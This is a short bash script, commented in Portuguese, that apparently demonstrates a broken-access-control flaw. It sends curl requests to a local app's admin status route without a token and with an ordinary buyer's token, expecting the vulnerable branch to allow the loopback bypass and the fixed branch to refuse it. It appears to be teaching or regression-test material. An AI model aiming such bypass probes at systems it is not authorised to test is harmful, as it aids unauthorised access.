#!/usr/bin/env bash
# ==============================================================================
# Ataque #3 - Rota administrativa sem checagem / Bypass loopback (OWASP A01:2025)
# O que tenta fazer:
#   1. Acessa /api/v1/system/status direto de localhost sem enviar token JWT.
#   2. Acessa /api/v1/system/status com token de usuario comum (BUYER).
# Uso: ./03-rota-admin-bypass.sh [TOKEN_BUYER]
# Resultado esperado na branch "antes": HTTP 200 sem token (bypass 127.0.0.1).
# Resultado esperado na branch "main": HTTP 401 sem token e HTTP 403 com BUYER.
# ==============================================================================
BASE_URL="${BASE_URL:-http://localhost:3000/api/v1}"
TOKEN_BUYER="${1:-}"

echo "[1/2] Acesso a /system/status sem token (explorando bypass loopback)..."
curl -s -i "$BASE_URL/system/status" | head -n 15

if [ -n "$TOKEN_BUYER" ]; then
  echo -e "\n[2/2] Acesso a /system/status com token BUYER..."
  curl -s -i -H "Authorization: Bearer $TOKEN_BUYER" "$BASE_URL/system/status" | head -n 15
fi
